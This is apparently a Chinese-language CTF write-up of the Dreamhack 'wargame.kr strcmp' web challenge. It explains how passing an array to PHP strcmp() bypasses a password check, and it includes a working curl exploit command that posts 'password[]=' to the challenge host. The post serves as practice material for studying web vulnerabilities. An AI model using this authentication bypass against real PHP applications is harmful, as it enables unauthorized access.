---
title: "wargame.kr strcmp"
description: "Dreamhack Blitz CTF #9"
pubDate: 2025-02-20T08:00:00+08:00
parentPost: "dreamhack"
isDraft: false
tags: ["Dreamhack", "Web"]
category: "Practice"
---

題目

> if you can bypass the strcmp function, you get the flag.

![index](../../../assets/images/blog/dreamhack/[wargame.kr]strcmp/image.png)

查看原始碼

![source code](../../../assets/images/blog/dreamhack/[wargame.kr]strcmp/image-1.png)

這是 PHP strcmp 漏洞，strcmp()在比較兩個字串時，如果相等就會回傳 0，提供 NULL 或 array 可能會讓 strcmp() 運行異常。

```sh
curl -X POST http://host1.dreamhack.games:9344/ -d "password[]="
```

![flag](../../../assets/images/blog/dreamhack/[wargame.kr]strcmp/image-2.png)
